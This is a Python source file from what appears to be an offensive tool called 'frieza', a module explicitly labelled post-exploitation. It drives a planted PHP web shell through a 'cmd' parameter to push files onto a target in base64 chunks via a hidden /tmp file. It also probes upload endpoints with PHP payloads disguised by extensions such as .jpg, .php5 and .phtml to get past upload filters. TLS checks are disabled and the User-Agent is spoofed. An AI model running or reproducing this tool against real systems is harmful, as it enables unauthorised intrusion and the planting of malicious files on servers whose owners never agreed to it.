# ============================================================================
# FILE: frieza/modules/file_upload.py - COMPLETE VERSION (Post-Exploitation)
# ============================================================================
import requests
import os
import urllib3
from urllib.parse import quote
import base64

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class FileUpload:
    """Advanced file upload testing and exploitation module."""
    
    def __init__(self, url, print_func=None):
        self.url = url
        self.print_func = print_func or (lambda x, c='white': print(x))
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.shell_url = f"{url}/shell.php"
    
    def upload_file(self, local_path, remote_path=None):
        """
        Upload a file to the remote system using multiple techniques.
        
        Args:
            local_path: Path to local file
            remote_path: Destination path on remote system
        
        Returns:
            str: Result message
        """
        if not os.path.exists(local_path):
            return f"Error: Local file '{local_path}' does not exist"
        
        if self.print_func:
            self.print_func(f"  📤 Uploading file: {local_path}", 'yellow')
        
        # Try multiple upload methods
        methods = [
            self._upload_via_post,
            self._upload_via_base64,
            self._upload_via_wget,
            self._upload_via_curl
        ]
        
        for method in methods:
            result = method(local_path, remote_path)
            if "successfully" in result.lower() or "uploaded" in result.lower():
                if self.print_func:
                    self.print_func(f"    ✓ {result}", 'green')
                return result
        
        return "✗ All upload methods failed"
    
    def _upload_via_post(self, local_path, remote_path):
        """Upload via HTTP POST."""
        try:
            with open(local_path, 'rb') as f:
                files = {'file': (os.path.basename(local_path), f, 'application/octet-stream')}
                
                upload_endpoints = [
                    f"{self.url}/upload.php",
                    f"{self.url}/file_upload.php",
                    f"{self.url}/uploader.php"
                ]
                
                for endpoint in upload_endpoints:
                    response = self.session.post(endpoint, files=files, timeout=15, verify=False)
                    
                    if response.status_code == 200 and ("success" in response.text.lower() or "uploaded" in response.text.lower()):
                        return f"File uploaded successfully via POST to {endpoint}"
        except Exception as e:
            pass
        
        return "POST upload failed"
    
    def _upload_via_base64(self, local_path, remote_path):
        """Upload via base64 encoding through shell."""
        try:
            if not remote_path:
                remote_path = f"/tmp/{os.path.basename(local_path)}"
            
            # Read and encode file
            with open(local_path, 'rb') as f:
                content = base64.b64encode(f.read()).decode()
            
            # Upload in chunks if large
            chunk_size = 1000
            for i in range(0, len(content), chunk_size):
                chunk = content[i:i+chunk_size]
                
                if i == 0:
                    command = f"echo '{chunk}' > /tmp/.upload_b64"
                else:
                    command = f"echo '{chunk}' >> /tmp/.upload_b64"
                
                self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=10, verify=False)
            
            # Decode and save
            command = f"base64 -d /tmp/.upload_b64 > {remote_path} && rm /tmp/.upload_b64"
            self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=10, verify=False)
            
            # Verify
            verify_cmd = f"ls -la {remote_path}"
            verify_response = self.session.get(f"{self.shell_url}?cmd={quote(verify_cmd)}", timeout=10, verify=False)
            
            if os.path.basename(local_path) in verify_response.text:
                return f"File uploaded successfully via base64 to {remote_path}"
        except Exception as e:
            pass
        
        return "Base64 upload failed"
    
    def _upload_via_wget(self, local_path, remote_path):
        """Upload by hosting locally and using wget on remote."""
        return "Wget upload requires external HTTP server (host file locally first)"
    
    def _upload_via_curl(self, local_path, remote_path):
        """Upload using curl on remote system."""
        return "Curl upload requires external HTTP server (host file locally first)"
    
    def test_upload_restrictions(self):
        """
        Test what upload restrictions are in place.
        
        Returns:
            dict: Test results
        """
        results = {
            'extension_filtering': [],
            'size_limit': None,
            'mime_checking': None,
            'successful_uploads': []
        }
        
        # Test extension filtering
        test_files = {
            'test.php': '<?php echo "test"; ?>',
            'test.jpg': '<?php echo "test"; ?>',
            'test.php.jpg': '<?php echo "test"; ?>',
            'test.php5': '<?php echo "test"; ?>',
            'test.phtml': '<?php echo "test"; ?>',
        }
        
        for filename, content in test_files.items():
            try:
                files = {'file': (filename, content, 'image/jpeg')}
                response = self.session.post(f"{self.url}/upload.php", files=files, timeout=10, verify=False)
                
                if response.status_code == 200 and 'success' in response.text.lower():
                    results['successful_uploads'].append(filename)
                    results['extension_filtering'].append(f"{filename} allowed")
            except:
                continue
        
        return results